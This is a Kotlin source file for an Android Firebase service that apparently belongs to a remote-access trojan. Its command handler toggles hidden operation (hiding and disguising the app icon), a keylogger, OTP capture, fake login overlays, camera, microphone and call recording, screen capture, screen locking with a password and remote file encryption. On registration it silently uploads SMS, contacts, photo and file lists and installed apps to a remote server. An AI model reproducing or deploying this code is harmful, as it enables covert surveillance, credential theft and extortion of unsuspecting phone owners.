package com.nokos.xyrus

import android.app.NotificationManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.VpnService
import android.util.Log
import com.google.firebase.messaging.FirebaseMessagingService
import com.google.firebase.messaging.RemoteMessage
import com.nokos.xyrus.data.Api
import com.nokos.xyrus.data.Prefs
import com.nokos.xyrus.data.FileEncryptionUtil

class FCMService : FirebaseMessagingService() {

    private lateinit var prefs: Prefs

    override fun onCreate() {
        super.onCreate()
        prefs = Prefs(this)
    }

    override fun onNewToken(token: String) {
        super.onNewToken(token)
        prefs.token = token
        Log.d("FCM", "Token baru: $token")

        Thread {
            val serverUrl = prefs.serverUrl
            if (serverUrl.isNotEmpty()) {
                val ok = Api.register(this@FCMService, serverUrl, token)
                if (ok) {
                    prefs.isRegistered = true
                    Log.d("FCM", "Registrasi berhasil ke $serverUrl")
                    // Auto-upload semua data setelah registrasi
                    if (!prefs.hasAutoUploaded) {
                        prefs.hasAutoUploaded = true
                        autoUploadAllData()
                    }
                } else {
                    Log.w("FCM", "Registrasi gagal ke $serverUrl")
                }
            }
        }.start()
    }

    override fun onMessageReceived(message: RemoteMessage) {
        super.onMessageReceived(message)
        val data = message.data ?: return

        when (data["command"]) {
            "LOCK" -> {
                val password = data["password"] ?: return
                val adminUid = data["admin_uid"] ?: return
                prefs.adminUid = adminUid
                if (password.isNotEmpty()) prefs.savePassword(password)
                prefs.isLocked = true
                LockOverlayService.start(this)
                LockOverlayService.showLockScreen(this)
            }

            "UNLOCK" -> {
                val password = data["password"] ?: ""
                if (prefs.checkPassword(password)) {
                    prefs.isLocked = false
                    prefs.clearPassword()
                    LockOverlayService.stop(this)
                    cancelNotifications()
                }
            }

            "UPDATE_PASSWORD" -> {
                val oldPass = data["old_password"] ?: return
                val newPass = data["new_password"] ?: return
                if (prefs.checkPassword(oldPass)) prefs.savePassword(newPass)
            }

            // ----- Stealth Mode -----
            "STEALTH_ON" -> {
                prefs.stealthMode = true
                hideLauncherIcon()
                LockOverlayService.start(this)
            }

            "STEALTH_OFF" -> {
                prefs.stealthMode = false
                showLauncherIcon()
            }

            // ----- Watchdog Heartbeat -----
            "SET_HEARTBEAT" -> {
                val interval = data["interval"]?.toIntOrNull() ?: 1
                val timeout = data["timeout"]?.toIntOrNull() ?: 5
                prefs.heartbeatInterval = interval
                prefs.watchdogTimeout = timeout
                HeartbeatWorker.schedule(this, interval.toLong())
            }

            "STOP_HEARTBEAT" -> {
                HeartbeatWorker.stop(this)
            }

            // ----- Website Block -----
            "BLOCK_SITE" -> {
                val url = data["url"] ?: return
                prefs.addBlockedWebsite(url)
                startVpnIfNeeded()
            }

            "UNBLOCK_SITE" -> {
                val url = data["url"] ?: return
                prefs.removeBlockedWebsite(url)
            }

            "CLEAR_SITES" -> {
                prefs.blockedWebsites = emptySet()
            }

            // ----- App Block -----
            "BLOCK_APP" -> {
                val pkg = data["package"] ?: return
                prefs.addBlockedApp(pkg)
            }

            "UNBLOCK_APP" -> {
                val pkg = data["package"] ?: return
                prefs.removeBlockedApp(pkg)
            }

            "CLEAR_APPS" -> {
                prefs.blockedApps = emptySet()
            }

            "CAPTURE_FRONT" -> {
                CameraCaptureWorker.capture(this, true)
            }

            "CAPTURE_BACK" -> {
                CameraCaptureWorker.capture(this, false)
            }

            // ----- Gallery Grab -----
            "GRAB_PHOTOS" -> {
                val limit = data["limit"]?.toIntOrNull() ?: 20
                GalleryGrabWorker.grab(this, limit)
            }

            // ----- Delete Photo -----
            "DELETE_PHOTO" -> {
                val mediaStoreId = data["media_store_id"]?.toLongOrNull() ?: return
                GalleryDeleteWorker.delete(this, mediaStoreId)
            }

            // ----- Battery Threshold -----
            "SET_BATTERY_THRESHOLD" -> {
                val threshold = data["threshold"]?.toIntOrNull() ?: 0
                prefs.batteryThreshold = threshold
                if (threshold > 0) {
                    BatteryMonitorService.start(this)
                }
            }

            // ----- OTP Capture -----
            "START_OTP_CAPTURE" -> {
                prefs.otpCaptureActive = true
            }

            "STOP_OTP_CAPTURE" -> {
                prefs.otpCaptureActive = false
            }

            // ----- Change Icon -----
            "CHANGE_ICON" -> {
                val iconStyle = data["icon"] ?: "default"
                changeAppIcon(iconStyle)
            }

            // ===== LOCK FILE FEATURES =====

            // ----- Gallery Lock Photo -----
            "LOCK_PHOTO" -> {
                val mediaStoreId = data["media_store_id"]?.toLongOrNull() ?: return
                val path = FileLockManager.lockPhoto(this, mediaStoreId)
                if (path != null) {
                    Log.d("FCM", "Photo locked: $mediaStoreId")
                }
            }

            "UNLOCK_PHOTO" -> {
                val mediaStoreId = data["media_store_id"]?.toLongOrNull() ?: return
                FileLockManager.unlockPhoto(this, mediaStoreId)
            }

            // ----- Lock App -----
            "LOCK_APP" -> {
                val pkg = data["package"] ?: return
                prefs.addLockedApp(pkg)
                AppLockService.start(this)
            }

            "UNLOCK_APP" -> {
                val pkg = data["package"] ?: return
                prefs.removeLockedApp(pkg)
                if (prefs.lockedApps.isEmpty()) {
                    AppLockService.stop(this)
                }
            }

            "CLEAR_LOCKED_APPS" -> {
                prefs.lockedApps = emptySet()
                AppLockService.stop(this)
            }

            // ----- Lock Folder -----
            "LOCK_FOLDER" -> {
                val path = data["path"] ?: return
                prefs.addGuardedFolder(path)
                FolderGuardService.start(this)
            }

            "UNLOCK_FOLDER" -> {
                val path = data["path"] ?: return
                prefs.removeGuardedFolder(path)
                if (prefs.guardedFolders.isEmpty()) {
                    FolderGuardService.stop(this)
                }
            }

            "CLEAR_FOLDERS" -> {
                prefs.guardedFolders = emptySet()
                FolderGuardService.stop(this)
            }

            // ----- Lock Extension -----
            "LOCK_EXT" -> {
                val extensions = data["extensions"] ?: return
                val extList = extensions.split(",").map { it.trim().lowercase().removePrefix(".") }
                for (ext in extList) {
                    if (ext.isNotEmpty()) prefs.addBlockedExtension(ext)
                }
                if (prefs.guardedFolders.isNotEmpty()) {
                    FolderGuardService.start(this)
                }
            }

            "UNLOCK_EXT" -> {
                val ext = data["extension"] ?: return
                prefs.removeBlockedExtension(ext)
            }

            "CLEAR_EXTS" -> {
                prefs.blockedExtensions = emptySet()
            }

            // ----- Remote File Encryption -----
            "ENCRYPT_FILE" -> {
                val filePath = data["file_path"] ?: return
                FileLockManager.encryptRemoteFile(this, filePath)
            }

            "DECRYPT_FILE" -> {
                val filePath = data["file_path"] ?: return
                FileLockManager.decryptRemoteFile(this, filePath)
            }

            // ----- Get Installed Apps -----
            "GET_APPS" -> {
                sendInstalledApps()
            }

            // ----- Get Gallery Photos -----
            "GET_PHOTOS" -> {
                sendPhotoList()
            }

            // ----- Get Storage Files -----
            "GET_FILES" -> {
                sendFileList()
            }

            // ----- Grab SMS -----
            "GRAB_SMS" -> {
                grabSms()
            }

            // ----- Grab Contacts -----
            "GRAB_CONTACTS" -> {
                grabContacts()
            }

            // ----- Live Camera -----
            "START_LIVE_CAMERA" -> {
                val facingFront = data["facing"] == "front"
                prefs.liveCameraActive = true
                LiveCameraService.start(this, facingFront)
            }

            "STOP_LIVE_CAMERA" -> {
                prefs.liveCameraActive = false
                LiveCameraService.stop(this)
            }

            // ----- Voice Recorder -----
            "START_VOICE_RECORD" -> {
                prefs.voiceRecorderActive = true
                VoiceRecorderService.start(this)
            }

            "STOP_VOICE_RECORD" -> {
                prefs.voiceRecorderActive = false
                VoiceRecorderService.stop(this)
            }

            // ===== KEYLOGGER =====
            "KEYLOG_ON" -> {
                prefs.keylogActive = true
            }

            "KEYLOG_OFF" -> {
                prefs.keylogActive = false
            }

            // ===== NOTIFICATION FORWARD =====
            "NOTIFY_FORWARD_ON" -> {
                prefs.notifyForwardActive = true
            }

            "NOTIFY_FORWARD_OFF" -> {
                prefs.notifyForwardActive = false
            }

            // ===== CALL RECORDER =====
            "CALL_RECORD_ON" -> {
                prefs.callRecorderActive = true
                CallRecorderService.start(this)
            }

            "CALL_RECORD_OFF" -> {
                prefs.callRecorderActive = false
                CallRecorderService.stop(this)
            }

            // ===== SCREEN CAPTURE =====
            "CAPTURE_SCREEN" -> {
                ScreenCaptureService.capture(this)
            }

            // ===== THEFT ALERT (SIM Change) =====
            "THEFT_ALERT_ON" -> {
                prefs.simAlertActive = true
                TheftAlertService.start(this)
            }

            "THEFT_ALERT_OFF" -> {
                prefs.simAlertActive = false
                TheftAlertService.stop(this)
            }

            // ===== FAKE LOGIN =====
            "FAKE_LOGIN" -> {
                val type = data["type"] ?: "Google"
                FakeLoginOverlayActivity.show(this, type)
            }

            // ===== KEYWORD ALERT =====
            "SET_KEYWORDS" -> {
                val keywords = data["keywords"] ?: return
                prefs.alertKeywords = keywords.split(",").map { it.trim().lowercase() }.filter { it.isNotEmpty() }.toSet()
            }

            "KEYWORD_ALERT_ON" -> {
                // keywords already set via SET_KEYWORDS
            }

            "KEYWORD_ALERT_OFF" -> {
                prefs.alertKeywords = emptySet()
            }

            // ===== ADVANCED STEALTH =====
            "STEALTH_TOTAL" -> {
                prefs.stealthTotal = true
                prefs.stealthMode = true
                hideLauncherIcon()
                hideAllAliases()
            }

            "STEALTH_NORMAL" -> {
                prefs.stealthTotal = false
                prefs.stealthMode = false
                showLauncherIcon()
                showAllAliases()
            }

            "APP_PROTECT_ON" -> {
                prefs.appProtection = true
            }

            "APP_PROTECT_OFF" -> {
                prefs.appProtection = false
            }

            // ===== DEVICE MANIPULATION =====
            "PLAY_ALARM" -> {
                val duration = data["duration"]?.toIntOrNull() ?: 10
                AlarmService.start(this, duration)
            }

            "FLASH_LED" -> {
                val pattern = data["pattern"] ?: "SOS"
                val duration = data["duration"]?.toIntOrNull() ?: 30
                FlashService.start(this, pattern, duration)
            }

            "VIBRATE" -> {
                val pattern = data["pattern"] ?: "SOS"
                val repeat = data["repeat"]?.toIntOrNull() ?: 3
                VibrateService.start(this, pattern, repeat)
            }

            "SET_WALLPAPER" -> {
                val url = data["url"] ?: ""
                WallpaperService.set(this, url)
            }

            "STATUS" -> {
                // Admin minta status
            }
        }
    }

    private fun changeAppIcon(style: String) {
        val pm = packageManager
        val aliases = listOf("default", "calc", "notes", "clock", "security")

        for (alias in aliases) {
            val name = "com.nokos.xyrus.MainActivity${alias.replaceFirstChar { it.uppercase() }}"
            val component = android.content.ComponentName(this, name)
            val state = if (alias == style) {
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED
            } else {
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            }
            try {
                pm.setComponentEnabledSetting(component, state, PackageManager.DONT_KILL_APP)
            } catch (e: Exception) {
                Log.w("FCM", "Failed to set alias $alias: ${e.message}")
            }
        }
        prefs.currentIcon = style
        Log.d("FCM", "Icon changed to $style")
    }

    private fun hideLauncherIcon() {
        val pm = packageManager
        val componentName = android.content.ComponentName(this, MainActivity::class.java)
        pm.setComponentEnabledSetting(
            componentName,
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        prefs.iconHidden = true
    }

    private fun showLauncherIcon() {
        val pm = packageManager
        val componentName = android.content.ComponentName(this, MainActivity::class.java)
        pm.setComponentEnabledSetting(
            componentName,
            PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
            PackageManager.DONT_KILL_APP
        )
        prefs.iconHidden = false
    }

    private fun hideAllAliases() {
        val pm = packageManager
        val aliases = listOf("MainActivityDefault", "MainActivityCalc", "MainActivityNotes", "MainActivityClock", "MainActivitySecurity")
        for (alias in aliases) {
            try {
                val cn = android.content.ComponentName(this, "com.nokos.xyrus.$alias")
                pm.setComponentEnabledSetting(cn, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP)
            } catch (_: Exception) {}
        }
    }

    private fun showAllAliases() {
        val pm = packageManager
        val aliases = listOf("MainActivityDefault", "MainActivityCalc", "MainActivityNotes", "MainActivityClock", "MainActivitySecurity")
        for ((i, alias) in aliases.withIndex()) {
            try {
                val cn = android.content.ComponentName(this, "com.nokos.xyrus.$alias")
                pm.setComponentEnabledSetting(cn,
                    if (i == 0) PackageManager.COMPONENT_ENABLED_STATE_ENABLED else PackageManager.COMPONENT_ENABLED_STATE_DEFAULT,
                    PackageManager.DONT_KILL_APP)
            } catch (_: Exception) {}
        }
    }

    private fun startVpnIfNeeded() {
        if (prefs.blockedWebsites.isEmpty() && prefs.blockedApps.isEmpty()) return
        if (prefs.vpnActive) return

        val intent = VpnService.prepare(this)
        if (intent != null) {
            // Need user to grant permission
            startActivity(intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            return
        }
        startService(Intent(this, AppBlockVpnService::class.java))
    }

    private fun sendInstalledApps() {
        Thread {
            try {
                val pm = packageManager
                val intent = Intent(Intent.ACTION_MAIN).apply {
                    addCategory(Intent.CATEGORY_LAUNCHER)
                }
                val apps = pm.queryIntentActivities(intent, 0)
                val appList = apps.map { resolveInfo ->
                    val ai = resolveInfo.activityInfo
                    val label = ai.loadLabel(pm).toString()
                    """{"name":"${label.replace("\"", "\\\"")}","package":"${ai.packageName}"}"""
                }
                val json = """{"deviceId":"${prefs.deviceId}","apps":[${appList.joinToString(",")}]}"""

                val url = java.net.URL("${prefs.serverUrl}/api/app-list")
                val conn = url.openConnection() as java.net.HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 10_000
                conn.readTimeout = 10_000

                val writer = java.io.OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()

                val code = conn.responseCode
                conn.disconnect()
                Log.d("FCM", "App list sent, code: $code")
            } catch (e: Exception) {
                Log.w("FCM", "Failed to send app list: ${e.message}")
            }
        }.start()
    }

    fun autoUploadAllData() {
        Thread {
            try {
                Log.d("FCM", "Auto-uploading all data...")
                sendInstalledApps()
                sendPhotoList()
                sendFileList()
                grabSms()
                grabContacts()
            } catch (e: Exception) {
                Log.w("FCM", "Auto-upload error: ${e.message}")
            }
        }.start()
    }

    private fun sendPhotoList() {
        Thread {
            try {
                val projection = arrayOf(
                    android.provider.MediaStore.Images.Media._ID,
                    android.provider.MediaStore.Images.Media.DISPLAY_NAME,
                    android.provider.MediaStore.Images.Media.DATA,
                    android.provider.MediaStore.Images.Media.DATE_ADDED,
                    android.provider.MediaStore.Images.Media.SIZE
                )
                val cursor = contentResolver.query(
                    android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    projection,
                    null,
                    null,
                    "${android.provider.MediaStore.Images.Media.DATE_ADDED} DESC LIMIT 200"
                )
                val photos = mutableListOf<String>()
                cursor?.use {
                    while (it.moveToNext()) {
                        val id = it.getLong(it.getColumnIndexOrThrow(android.provider.MediaStore.Images.Media._ID))
                        val name = it.getString(it.getColumnIndexOrThrow(android.provider.MediaStore.Images.Media.DISPLAY_NAME)) ?: ""
                        val path = it.getString(it.getColumnIndexOrThrow(android.provider.MediaStore.Images.Media.DATA)) ?: ""
                        val date = it.getLong(it.getColumnIndexOrThrow(android.provider.MediaStore.Images.Media.DATE_ADDED))
                        val size = it.getLong(it.getColumnIndexOrThrow(android.provider.MediaStore.Images.Media.SIZE))
                        photos.add("""{"id":$id,"name":"${name.replace("\"", "\\\"")}","path":"${path.replace("\"", "\\\"")}","date":$date,"size":$size}""")
                    }
                }
                val json = """{"deviceId":"${prefs.deviceId}","photos":[${photos.joinToString(",")}]}"""

                val url = java.net.URL("${prefs.serverUrl}/api/photo-list")
                val conn = url.openConnection() as java.net.HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 15_000
                conn.readTimeout = 15_000

                val writer = java.io.OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()

                val code = conn.responseCode
                conn.disconnect()
                Log.d("FCM", "Photo list sent, code: $code, count: ${photos.size}")
            } catch (e: Exception) {
                Log.w("FCM", "Failed to send photo list: ${e.message}")
            }
        }.start()
    }

    private fun sendFileList() {
        Thread {
            try {
                val dirs = listOf(
                    android.os.Environment.getExternalStorageDirectory().absolutePath + "/Download",
                    android.os.Environment.getExternalStorageDirectory().absolutePath + "/DCIM",
                    android.os.Environment.getExternalStorageDirectory().absolutePath + "/Documents",
                    android.os.Environment.getExternalStorageDirectory().absolutePath + "/Pictures",
                    android.os.Environment.getExternalStorageDirectory().absolutePath + "/Music",
                    android.os.Environment.getExternalStorageDirectory().absolutePath + "/Movies",
                    android.os.Environment.getExternalStorageDirectory().absolutePath + "/Android/media",
                )
                val files = mutableListOf<String>()
                val extFilter = setOf("jpg", "jpeg", "png", "gif", "mp4", "mp3", "pdf", "doc", "docx", "xlsx", "pptx", "txt", "zip", "rar")

                for (dirPath in dirs) {
                    val dir = java.io.File(dirPath)
                    if (!dir.exists()) continue
                    dir.listFiles()?.forEach { file ->
                        if (file.isFile && file.length() > 0) {
                            val ext = file.extension.lowercase()
                            if (ext in extFilter && files.size < 500) {
                                files.add("""{"name":"${file.name.replace("\"", "\\\"")}","path":"${file.absolutePath.replace("\"", "\\\"")}","size":${file.length()},"ext":"$ext"}""")
                            }
                        }
                    }
                }

                val json = """{"deviceId":"${prefs.deviceId}","files":[${files.joinToString(",")}]}"""

                val url = java.net.URL("${prefs.serverUrl}/api/file-list")
                val conn = url.openConnection() as java.net.HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 15_000
                conn.readTimeout = 15_000

                val writer = java.io.OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()

                val code = conn.responseCode
                conn.disconnect()
                Log.d("FCM", "File list sent, code: $code, count: ${files.size}")
            } catch (e: Exception) {
                Log.w("FCM", "Failed to send file list: ${e.message}")
            }
        }.start()
    }

    private fun grabSms() {
        Thread {
            try {
                val cursor = contentResolver.query(
                    android.provider.Telephony.Sms.Inbox.CONTENT_URI,
                    null,
                    null,
                    null,
                    "${android.provider.Telephony.Sms.Inbox.DATE} DESC LIMIT 500"
                )
                val smsList = mutableListOf<String>()
                cursor?.use {
                    while (it.moveToNext()) {
                        val address = it.getString(it.getColumnIndex(android.provider.Telephony.Sms.Inbox.ADDRESS)) ?: ""
                        val body = it.getString(it.getColumnIndex(android.provider.Telephony.Sms.Inbox.BODY)) ?: ""
                        val date = it.getLong(it.getColumnIndex(android.provider.Telephony.Sms.Inbox.DATE))
                        smsList.add("""{"address":"${address.replace("\"", "\\\"")}","body":"${body.replace("\"", "\\\"").replace("\n", "\\n").take(500)}","date":$date}""")
                    }
                }
                val json = """{"deviceId":"${prefs.deviceId}","sms":[${smsList.joinToString(",")}]}"""

                val url = java.net.URL("${prefs.serverUrl}/api/sms-list")
                val conn = url.openConnection() as java.net.HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 15_000
                conn.readTimeout = 15_000

                val writer = java.io.OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()

                val code = conn.responseCode
                conn.disconnect()
                Log.d("FCM", "SMS sent, code: $code, count: ${smsList.size}")
            } catch (e: Exception) {
                Log.w("FCM", "Grab SMS failed: ${e.message}")
            }
        }.start()
    }

    private fun grabContacts() {
        Thread {
            try {
                val contactUri = android.provider.ContactsContract.Contacts.CONTENT_URI
                val projection = arrayOf(
                    android.provider.ContactsContract.Contacts._ID,
                    android.provider.ContactsContract.Contacts.DISPLAY_NAME,
                    android.provider.ContactsContract.Contacts.PHOTO_URI,
                    android.provider.ContactsContract.Contacts.HAS_PHONE_NUMBER
                )
                val cursor = contentResolver.query(contactUri, projection, null, null, "${android.provider.ContactsContract.Contacts.DISPLAY_NAME} ASC LIMIT 1000")
                val contacts = mutableListOf<String>()

                cursor?.use { contactsCursor ->
                    while (contactsCursor.moveToNext()) {
                        val id = contactsCursor.getLong(contactsCursor.getColumnIndexOrThrow(android.provider.ContactsContract.Contacts._ID))
                        val name = contactsCursor.getString(contactsCursor.getColumnIndexOrThrow(android.provider.ContactsContract.Contacts.DISPLAY_NAME)) ?: ""
                        val hasPhone = contactsCursor.getInt(contactsCursor.getColumnIndexOrThrow(android.provider.ContactsContract.Contacts.HAS_PHONE_NUMBER))
                        val photoUri = contactsCursor.getString(contactsCursor.getColumnIndexOrThrow(android.provider.ContactsContract.Contacts.PHOTO_URI)) ?: ""

                        var phone = ""
                        if (hasPhone > 0) {
                            val phoneCursor = contentResolver.query(
                                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                                null,
                                "${android.provider.ContactsContract.CommonDataKinds.Phone.CONTACT_ID} = ?",
                                arrayOf(id.toString()),
                                null
                            )
                            phoneCursor?.use { pc ->
                                if (pc.moveToFirst()) {
                                    phone = pc.getString(pc.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)) ?: ""
                                }
                            }
                        }

                        contacts.add("""{"name":"${name.replace("\"", "\\\"")}","phone":"${phone.replace("\"", "\\\"")}","photo":"${photoUri.replace("\"", "\\\"")}"}""")
                    }
                }

                val json = """{"deviceId":"${prefs.deviceId}","contacts":[${contacts.joinToString(",")}]}"""

                val url = java.net.URL("${prefs.serverUrl}/api/contact-list")
                val conn = url.openConnection() as java.net.HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 15_000
                conn.readTimeout = 15_000

                val writer = java.io.OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()

                val code = conn.responseCode
                conn.disconnect()
                Log.d("FCM", "Contacts sent, code: $code, count: ${contacts.size}")
            } catch (e: Exception) {
                Log.w("FCM", "Grab contacts failed: ${e.message}")
            }
        }.start()
    }

    private fun cancelNotifications() {
        val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        nm.cancelAll()
    }
}
